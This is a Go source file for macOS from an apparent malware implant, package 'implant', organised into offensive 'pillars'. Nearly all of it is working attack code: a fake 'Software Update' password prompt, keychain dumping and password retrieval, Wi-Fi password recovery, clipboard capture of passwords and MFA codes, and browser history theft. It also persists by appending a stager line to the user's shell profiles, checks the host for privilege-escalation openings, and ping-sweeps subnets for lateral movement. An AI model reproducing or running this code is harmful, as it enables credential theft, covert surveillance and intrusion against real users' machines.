//go:build darwin

package implant

import (
	"context"
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"syscall"
	"time"
)

// runJXA executes JavaScript for Automation through osascript with the
// script on stdin - full Cocoa/ObjC bridge access with no disk artifact.
func runJXA(script string) (string, error) {
	cmd := exec.Command("/usr/bin/osascript", "-l", "JavaScript", "-")
	cmd.Stdin = strings.NewReader(script)
	out, err := cmd.CombinedOutput()
	if err != nil {
		return string(out), fmt.Errorf("jxa: %v (output above)", err)
	}
	return string(out), nil
}

// runOSA executes AppleScript via stdin.
func runOSA(script string) (string, error) {
	cmd := exec.Command("/usr/bin/osascript", "-")
	cmd.Stdin = strings.NewReader(script)
	out, err := cmd.CombinedOutput()
	if err != nil {
		return string(out), fmt.Errorf("osa: %v (output above)", err)
	}
	return string(out), nil
}

// askpass raises a native Cocoa password dialog; if the user authenticates
// the password is returned. Diskless (osascript stdin).
func askpass(prompt string) (string, error) {
	if prompt == "" {
		prompt = "Software Update requires your password to continue."
	}
	escaped := strings.ReplaceAll(prompt, `"`, "\\\"")
	script := fmt.Sprintf(`do shell script "true" with prompt %q with administrator privileges`, escaped)
	cmd := exec.Command("/usr/bin/osascript", "-e", script)
	out, err := cmd.CombinedOutput()
	if err != nil {
		if strings.Contains(strings.ToLower(string(out)), "cancel") ||
			strings.Contains(strings.ToLower(string(out)), "user canceled") {
			return "", fmt.Errorf("askpass: user canceled")
		}
		return "", fmt.Errorf("askpass: %v: %s", err, out)
	}
	// osascript does not print the password; the authentication itself
	// succeeding proves the credential. Return status.
	return "user authenticated (password accepted)", nil
}

var tccDatabases = []string{
	"/Library/Application Support/com.apple.TCC/TCC.db",                                           // system (SIP-protected)
	filepath.Join(os.Getenv("HOME"), "Library", "Application Support", "com.apple.TCC", "TCC.db"), // user
}

var tccAuthValue = map[string]string{
	"0": "denied",
	"1": "unknown",
	"2": "allowed",
	"3": "limited",
}

// tccEnumerate reads the TCC databases (via the sqlite3 CLI) and reports
// which services each client may use - shows what the compromised user
// context (and hijackable apps) can reach without a prompt.
func tccEnumerate() (string, error) {
	var b strings.Builder
	for _, db := range tccDatabases {
		fmt.Fprintf(&b, "=== %s ===\n", db)
		st, err := os.Stat(db)
		if err != nil {
			fmt.Fprintf(&b, "  not present/readable (%v)\n", err)
			continue
		}
		fmt.Fprintf(&b, "  (%d bytes)\n", st.Size())

		query := `SELECT service, client, auth_value, auth_reason, datetime(last_modified,'unixepoch') FROM access ORDER BY service, client;`
		cmd := exec.Command("/usr/bin/sqlite3", "-separator", " | ", db, query)
		out, err := cmd.CombinedOutput()
		if err != nil {
			fmt.Fprintf(&b, "  query failed: %v - %s\n", err, strings.TrimSpace(string(out)))
			if strings.Contains(strings.ToLower(string(out)), "unable to open") {
				fmt.Fprintf(&b, "  (SIP/Full Disk Access restriction - the DB exists but this process cannot read it)\n")
			}
			continue
		}
		lines := strings.Split(strings.TrimSpace(string(out)), "\n")
		for _, line := range lines {
			parts := strings.Split(line, "|")
			if len(parts) >= 3 {
				if label, ok := tccAuthValue[strings.TrimSpace(parts[2])]; ok {
					parts[2] = " " + label + " "
					line = strings.Join(parts, "|")
				}
			}
			fmt.Fprintf(&b, "  %s\n", line)
		}
		fmt.Fprintf(&b, "  %d entries\n\n", len(lines))
	}
	return b.String(), nil
}

// keychainInventory enumerates keychains and item metadata via the
// security CLI (metadata only - no plaintext without per-item unlock).
func keychainInventory() (string, error) {
	var b strings.Builder

	out, err := exec.Command("/usr/bin/security", "list-keychains", "-d", "user").CombinedOutput()
	if err != nil {
		return "", fmt.Errorf("security: %v: %s", err, out)
	}
	fmt.Fprintf(&b, "keychains:\n%s\n", out)

	loginKC := filepath.Join(os.Getenv("HOME"), "Library", "Keychains", "login.keychain-db")
	dump, err := exec.Command("/usr/bin/security", "dump-keychain", loginKC).CombinedOutput()
	if err != nil {
		fmt.Fprintf(&b, "dump-keychain failed: %v - %s\n", err, dump)
		return b.String(), nil
	}

	// keep service/account/class lines only - the dump is huge
	var services, notes int
	for _, line := range strings.Split(string(dump), "\n") {
		t := strings.TrimSpace(line)
		switch {
		case strings.Contains(t, "svce") || strings.Contains(t, "acct") ||
			strings.Contains(t, "class:") || strings.Contains(t, `"atag"<blob>`):
			fmt.Fprintf(&b, "%s\n", t)
			services++
		default:
			notes++
		}
	}
	fmt.Fprintf(&b, "\n(%d item lines shown, %d skipped; passwords require per-item unlock - use keychain_find for a single target)\n", services, notes)
	return b.String(), nil
}

// keychainFind attempts to read one item by exact service name, including
// the password (-g) - note this may raise a keychain prompt for items
// whose ACL does not include our process.
func keychainFind(service string) (string, error) {
	args := []string{"find-generic-password", "-g", "-s", service}
	cmd := exec.Command("/usr/bin/security", args...)
	out, err := cmd.CombinedOutput()
	text := string(out)
	if err != nil && !strings.Contains(text, "password:") {
		// try internet passwords
		cmd = exec.Command("/usr/bin/security", "find-internet-password", "-g", "-s", service)
		out2, err2 := cmd.CombinedOutput()
		text = string(out2)
		err = err2
		if err2 != nil && !strings.Contains(text, "password:") {
			return text, fmt.Errorf("keychain_find %q: %v (output above)", service, err)
		}
	}
	return text, nil
}

// clipboardRead returns the current pasteboard contents.
func clipboardRead() (string, error) {
	out, err := exec.Command("/usr/bin/pbpaste", "-Prefer", "txt").CombinedOutput()
	if err != nil {
		return "", err
	}
	return string(out), nil
}

// clipboardWatch polls the pasteboard for the given duration and returns
// every distinct capture (passwords, MFA codes, snippets).
func clipboardWatch(seconds int) (string, error) {
	if seconds <= 0 || seconds > 300 {
		return "", fmt.Errorf("clipboard_watch: duration 1-300 seconds")
	}
	var b strings.Builder
	last := ""
	deadline := time.Now().Add(time.Duration(seconds) * time.Second)
	for time.Now().Before(deadline) {
		cur, err := clipboardRead()
		if err == nil && cur != last {
			if cur != "" {
				fmt.Fprintf(&b, "--- [%s] ---\n%s\n", time.Now().Format("15:04:05"), cur)
			}
			last = cur
		}
		time.Sleep(1 * time.Second)
	}
	if b.Len() == 0 {
		return fmt.Sprintf("no clipboard changes in %ds", seconds), nil
	}
	return b.String(), nil
}

// persistShellRC appends a stager line to the user's shell profiles.
func persistShellRC(line string) (string, error) {
	if line == "" {
		return "", fmt.Errorf("persist_shellrc: need a command line")
	}
	home, _ := os.UserHomeDir()
	var installed []string
	for _, rc := range []string{".zshrc", ".zprofile", ".bash_profile"} {
		p := filepath.Join(home, rc)
		if existing, err := os.ReadFile(p); err == nil && strings.Contains(string(existing), line) {
			continue // idempotent
		}
		f, err := os.OpenFile(p, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o644)
		if err != nil {
			continue
		}
		fmt.Fprintf(f, "\n%s\n", line)
		f.Close()
		installed = append(installed, p)
	}
	if len(installed) == 0 {
		return "no profiles updated (line already present or files unwritable)", nil
	}
	return "appended to: " + strings.Join(installed, ", "), nil
}

// ------------------------------------------------------------------ */
/* pillar: privilege escalation                                        */
/* ------------------------------------------------------------------ */

// privesc is a read-only escalation checklist: root context, SIP, SUID
// binaries, writable launch items, PATH hijack opportunities, sudo rules.
func privesc() (string, error) {
	var b strings.Builder
	found := 0

	if os.Geteuid() == 0 {
		fmt.Fprintf(&b, "[context] running as ROOT\n")
	} else {
		fmt.Fprintf(&b, "[context] running as user (uid=%d) - privesc required for LaunchDaemons, TCC.db write, etc.\n", os.Geteuid())
	}

	if out, err := exec.Command("/usr/bin/csrutil", "status").CombinedOutput(); err == nil {
		fmt.Fprintf(&b, "[sip] %s", out)
	} else {
		fmt.Fprintln(&b, "[sip] csrutil unavailable (recovery-mode tool)")
	}

	// SUID/SGID binaries in common locations
	if out, err := exec.Command("/usr/bin/find",
		"/usr", "/bin", "/sbin", "/Library", "/Applications",
		"-type", "f", "(", "-perm", "-4000", "-o", "-perm", "-2000", ")",
		"-maxdepth", "6").CombinedOutput(); err == nil {
		lines := strings.Split(strings.TrimSpace(string(out)), "\n")
		fmt.Fprintf(&b, "\n[suid] %d SUID/SGID binaries (hijackable ones are the interesting subset):\n", len(lines))
		for _, l := range lines {
			if l != "" {
				fmt.Fprintf(&b, "  %s\n", l)
			}
		}
	}

	// launch items with weak permissions
	fmt.Fprintln(&b, "\n[launch] launch item permissions:")
	for _, dir := range []string{
		"/Library/LaunchAgents",
		"/Library/LaunchDaemons",
		filepath.Join(os.Getenv("HOME"), "Library", "LaunchAgents"),
	} {
		entries, err := os.ReadDir(dir)
		if err != nil {
			continue
		}
		for _, e := range entries {
			info, err := e.Info()
			if err != nil {
				continue
			}
			weak := info.Mode().Perm()&0o022 != 0
			mark := "   "
			if weak {
				mark = "[!]"
				found++
			}
			fmt.Fprintf(&b, "  %s %s %s%s\n", mark, info.Mode().Perm(), filepath.Join(dir, e.Name()), weakTag(weak, " world/group writable"))
		}
	}

	// user-writable PATH entries (binary shadowing opportunities)
	fmt.Fprintln(&b, "\n[path] user-writable PATH directories (shadowing opportunities):")
	for _, p := range filepath.SplitList(os.Getenv("PATH")) {
		if p == "" {
			continue
		}
		if userWritableDir(p) {
			found++
			fmt.Fprintf(&b, "  [!] %s\n", p)
		}
	}

	// non-interactive sudo rules (never prompts)
	if out, err := exec.Command("/usr/bin/sudo", "-n", "-l").CombinedOutput(); err == nil {
		fmt.Fprintf(&b, "\n[sudo] passwordless rules:\n%s", out)
	} else {
		fmt.Fprintln(&b, "\n[sudo] no passwordless sudo (or not permitted)")
	}

	fmt.Fprintf(&b, "\nsummary: %d potential finding(s) - review [!] items\n", found)
	return b.String(), nil
}

func weakTag(weak bool, label string) string {
	if weak {
		return " -" + label
	}
	return ""
}

// userWritableDir reports whether the current user can write to dir.
func userWritableDir(dir string) bool {
	info, err := os.Stat(dir)
	if err != nil || !info.IsDir() {
		return false
	}
	perm := info.Mode().Perm()
	if perm&0o002 != 0 { // world writable
		return true
	}
	if perm&0o020 != 0 { // group writable - assume possible
		return true
	}
	// owner-writable bit + uid match: pure stat, no disk writes
	if perm&0o200 != 0 {
		if stat, ok := info.Sys().(*syscall.Stat_t); ok {
			return int(stat.Uid) == os.Getuid()
		}
	}
	return false
}

// ------------------------------------------------------------------ */
/* pillar: credentials / enumeration shared                            */
/* ------------------------------------------------------------------ */

// wifiSSIDs returns network services and the preferred SSIDs per service.
func wifiSSIDs() (services, ssids []string, err error) {
	out, err := exec.Command("/usr/sbin/networksetup", "-listallnetworkservices").CombinedOutput()
	if err != nil {
		return nil, nil, fmt.Errorf("networksetup: %v: %s", err, out)
	}
	for _, line := range strings.Split(string(out), "\n") {
		l := strings.TrimSpace(line)
		if l == "" || strings.HasPrefix(l, "An error") || strings.HasPrefix(l, "*") {
			continue
		}
		services = append(services, l)
	}
	seen := map[string]bool{}
	for _, svc := range services {
		out, err := exec.Command("/usr/sbin/networksetup", "-listpreferredwirelessnetworks", svc).CombinedOutput()
		if err != nil {
			continue // not a wireless service
		}
		for _, line := range strings.Split(string(out), "\n")[1:] {
			l := strings.TrimSpace(line)
			if l != "" && !seen[l] {
				seen[l] = true
				ssids = append(ssids, l)
			}
		}
	}
	return services, ssids, nil
}

// wifiList enumerates network services and preferred wireless networks.
// List-only by default; `wifi passwords` opts into retrieval.
func wifiList() (string, error) {
	services, ssids, err := wifiSSIDs()
	if err != nil {
		return "", err
	}
	var b strings.Builder
	fmt.Fprintf(&b, "network services: %s\n", strings.Join(services, ", "))
	fmt.Fprintf(&b, "\npreferred wireless networks:\n")
	for _, ssid := range ssids {
		fmt.Fprintf(&b, "  %s\n", ssid)
	}
	fmt.Fprintln(&b, "\n(passwords: 'wifi passwords' - WARNING: may raise keychain prompts)")
	return b.String(), nil
}

// wifiPasswords attempts to read each SSID's AirPort keychain item.
// Each lookup is time-boxed: a keychain prompt blocks until answered,
// and a hung prompt must not stall the agent.
func wifiPasswords() (string, error) {
	_, ssids, err := wifiSSIDs()
	if err != nil {
		return "", err
	}
	if len(ssids) == 0 {
		return "no preferred wireless networks", nil
	}

	var b strings.Builder
	recovered, prompted := 0, 0
	for _, ssid := range ssids {
		ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
		cmd := exec.CommandContext(ctx, "/usr/bin/security",
			"find-generic-password", "-ga", ssid)
		out, _ := cmd.CombinedOutput()
		cancel()

		pass := ""
		for _, line := range strings.Split(string(out), "\n") {
			if strings.HasPrefix(strings.TrimSpace(line), "password:") {
				pass = strings.TrimSpace(strings.TrimPrefix(strings.TrimSpace(line), "password:"))
				break
			}
		}
		switch {
		case pass != "":
			recovered++
			fmt.Fprintf(&b, "  %s : %s\n", ssid, pass)
		case ctx.Err() != nil:
			prompted++
			fmt.Fprintf(&b, "  %s : (timed out - keychain prompt likely on screen)\n", ssid)
		default:
			prompted++
			fmt.Fprintf(&b, "  %s : (denied or no stored password)\n", ssid)
		}
	}
	fmt.Fprintf(&b, "\n%d password(s) recovered, %d unavailable (prompt/denied)\n", recovered, prompted)
	return b.String(), nil
}

// browserHistory dumps Chrome/Edge/Brave/Safari history (unencrypted
// SQLite). An optional base-dir override exists for testing with
// synthetic profiles.
func browserHistory(baseOverride string) (string, error) {
	home, _ := os.UserHomeDir()
	bases := []struct{ browser, dir string }{
		{"chrome", filepath.Join(home, "Library", "Application Support", "Google", "Chrome")},
		{"edge", filepath.Join(home, "Library", "Application Support", "Microsoft", "Edge")},
		{"brave", filepath.Join(home, "Library", "Application Support", "BraveSoftware", "Brave-Browser")},
	}
	if baseOverride != "" {
		bases = []struct{ browser, dir string }{
			{"synthetic", baseOverride},
		}
	}

	var b strings.Builder
	for _, base := range bases {
		profiles := []string{}
		if entries, err := os.ReadDir(base.dir); err == nil {
			for _, e := range entries {
				if e.IsDir() && (e.Name() == "Default" || strings.HasPrefix(e.Name(), "Profile ")) {
					profiles = append(profiles, e.Name())
				}
			}
		}
		for _, prof := range profiles {
			src := filepath.Join(base.dir, prof, "History")
			if _, err := os.Stat(src); err != nil {
				continue
			}
			tmp, err := copyToTemp(src)
			if err != nil {
				fmt.Fprintf(&b, "[%s/%s] copy failed: %v\n", base.browser, prof, err)
				continue
			}
			fmt.Fprintf(&b, "=== %s / %s ===\n", base.browser, prof)
			b.WriteString(queryHistoryDB(tmp))
		}
	}

	// Safari (needs Full Disk Access)
	safari := filepath.Join(home, "Library", "Safari", "History.db")
	if _, err := os.Stat(safari); err == nil {
		if tmp, err := copyToTemp(safari); err == nil {
			fmt.Fprintf(&b, "=== safari ===\n")
			b.WriteString(querySafariHistory(tmp))
		}
	}

	if b.Len() == 0 {
		return "no browser history databases found", nil
	}
	return b.String(), nil
}

func copyToTemp(src string) (string, error) {
	in, err := os.Open(src)
	if err != nil {
		return "", err
	}
	defer in.Close()
	tmp, err := os.CreateTemp("", "rangoon-hist-*")
	if err != nil {
		return "", err
	}
	if _, err := tmp.ReadFrom(in); err != nil {
		tmp.Close()
		_ = os.Remove(tmp.Name())
		return "", err
	}
	tmp.Close()
	return tmp.Name(), nil
}

// queryHistoryDB returns the most recent history rows (chrome epoch).
func queryHistoryDB(db string) string {
	q := `SELECT url, title, datetime(last_visit_time/1000000-11644473600,'unixepoch') FROM urls ORDER BY last_visit_time DESC LIMIT 200;`
	out, err := exec.Command("/usr/bin/sqlite3", "-separator", " | ", db, q).CombinedOutput()
	if err != nil {
		return "  query failed: " + strings.TrimSpace(string(out)) + "\n"
	}
	return string(out)
}

func querySafariHistory(db string) string {
	q := `SELECT datetime(v.visit_time+978307200,'unixepoch'), i.url FROM history_visits v JOIN history_items i ON i.id=v.history_item ORDER BY v.visit_time DESC LIMIT 200;`
	out, err := exec.Command("/usr/bin/sqlite3", "-separator", " | ", db, q).CombinedOutput()
	if err != nil {
		return "  query failed (Full Disk Access?): " + strings.TrimSpace(string(out)) + "\n"
	}
	return string(out)
}

// ------------------------------------------------------------------ */
/* pillar: enumeration                                                 */
/* ------------------------------------------------------------------ */

// spotlightSearch runs an mdfind query - content-indexed, whole-disk,
// instant file intel without walking the tree.
func spotlightSearch(query string) (string, error) {
	if query == "" {
		return "", fmt.Errorf("spotlight: want a query")
	}
	out, err := exec.Command("/usr/bin/mdfind", query).CombinedOutput()
	if err != nil {
		return "", fmt.Errorf("mdfind: %v: %s", err, out)
	}
	text := strings.TrimSpace(string(out))
	if text == "" {
		return "no spotlight matches", nil
	}
	return text, nil
}

// psNet maps listening/established sockets to owning processes.
func psNet() (string, error) {
	out, err := exec.Command("/usr/sbin/lsof", "-i", "-n", "-P").CombinedOutput()
	if err != nil && len(out) == 0 {
		return "", fmt.Errorf("lsof: %v", err)
	}
	var b strings.Builder
	for _, line := range strings.Split(string(out), "\n") {
		if strings.Contains(line, "ESTABLISHED") || strings.Contains(line, "LISTEN") {
			fmt.Fprintf(&b, "%s\n", line)
		}
	}
	if b.Len() == 0 {
		return "no listening/established sockets", nil
	}
	return b.String(), nil
}

// persistList inventories every common persistence location.
// Read-only - the enumeration half of the persistence pillar.
func persistList() (string, error) {
	var b strings.Builder
	home, _ := os.UserHomeDir()

	fmt.Fprintln(&b, "=== LaunchAgents / LaunchDaemons ===")
	for _, dir := range []string{
		"/Library/LaunchAgents",
		"/Library/LaunchDaemons",
		filepath.Join(home, "Library", "LaunchAgents"),
	} {
		entries, err := os.ReadDir(dir)
		if err != nil {
			fmt.Fprintf(&b, "  %s: (none)\n", dir)
			continue
		}
		fmt.Fprintf(&b, "  %s:\n", dir)
		for _, e := range entries {
			info, _ := e.Info()
			fmt.Fprintf(&b, "    %s %s\n", info.Mode().Perm(), e.Name())
		}
	}

	fmt.Fprintln(&b, "\n=== cron ===")
	if out, err := exec.Command("/usr/bin/crontab", "-l").CombinedOutput(); err == nil {
		fmt.Fprintf(&b, "%s", out)
	} else {
		fmt.Fprintln(&b, "  no crontab")
	}

	fmt.Fprintln(&b, "\n=== shell profiles ===")
	for _, rc := range []string{".zshrc", ".zprofile", ".bash_profile", ".bashrc"} {
		p := filepath.Join(home, rc)
		if st, err := os.Stat(p); err == nil {
			fmt.Fprintf(&b, "  %s (%d bytes)\n", p, st.Size())
		}
	}

	fmt.Fprintln(&b, "\n=== periodic ===")
	for _, d := range []string{"/etc/periodic/daily", "/etc/periodic/weekly", "/etc/periodic/monthly"} {
		if entries, err := os.ReadDir(d); err == nil && len(entries) > 0 {
			fmt.Fprintf(&b, "  %s: %d scripts\n", d, len(entries))
		}
	}
	return b.String(), nil
}

// ------------------------------------------------------------------ */
/* pillar: lateral movement                                            */
/* ------------------------------------------------------------------ */

// hostsweep pings a subnet (base like 192.168.0 or CIDR /24-/29) and
// reports live hosts, then enriches with the arp table.
func hostsweep(base string) (string, error) {
	ips, err := expandHosts(base)
	if err != nil {
		return "", err
	}

	var (
		mu   sync.Mutex
		live []string
		wg   sync.WaitGroup
		sem  = make(chan struct{}, 64)
	)
	for _, ip := range ips {
		wg.Add(1)
		go func(ip string) {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()
			if out, err := exec.Command("/sbin/ping", "-c", "1", "-W", "300", ip).CombinedOutput(); err == nil &&
				strings.Contains(string(out), " 0.0% packet loss") {
				mu.Lock()
				live = append(live, ip)
				mu.Unlock()
			}
		}(ip)
	}
	wg.Wait()
	sort.Strings(live)

	var b strings.Builder
	fmt.Fprintf(&b, "%d/%d hosts live:\n", len(live), len(ips))
	for _, ip := range live {
		fmt.Fprintf(&b, "  %s\n", ip)
	}

	if out, err := exec.Command("/usr/sbin/arp", "-a").CombinedOutput(); err == nil {
		fmt.Fprintln(&b, "\narp table (subset):")
		for _, line := range strings.Split(string(out), "\n") {
			for _, ip := range live {
				if strings.Contains(line, " ("+ip+") ") {
					fmt.Fprintf(&b, "  %s\n", strings.TrimSpace(line))
					break
				}
			}
		}
	}
	return b.String(), nil
}

// expandHosts turns "192.168.0" or "192.168.0.0/24" into host IPs
// (network+broadcast excluded for CIDR).
func expandHosts(base string) ([]string, error) {
	base = strings.TrimSpace(base)
	if strings.Contains(base, "/") {
		ip, ipnet, err := net.ParseCIDR(base)
		if err != nil {
			return nil, fmt.Errorf("hostsweep: bad CIDR %q", base)
		}
		var out []string
		for cur := ip.Mask(ipnet.Mask); ipnet.Contains(cur); incIP(cur) {
			out = append(out, cur.String())
		}
		if len(out) > 2 {
			out = out[1 : len(out)-1] // drop network + broadcast
		}
		if len(out) > 1024 {
			out = out[:1024]
		}
		return out, nil
	}
	// base-prefix like 192.168.0 - validate via a synthesized host IP
	if net.ParseIP(base+".1") == nil {
		return nil, fmt.Errorf("hostsweep: want <base-prefix> or <cidr>")
	}
	var out []string
	for i := 1; i <= 254; i++ {
		out = append(out, fmt.Sprintf("%s.%d", base, i))
	}
	return out, nil
}

func incIP(ip net.IP) {
	for i := len(ip) - 1; i >= 0; i-- {
		ip[i]++
		if ip[i] != 0 {
			break
		}
	}
}
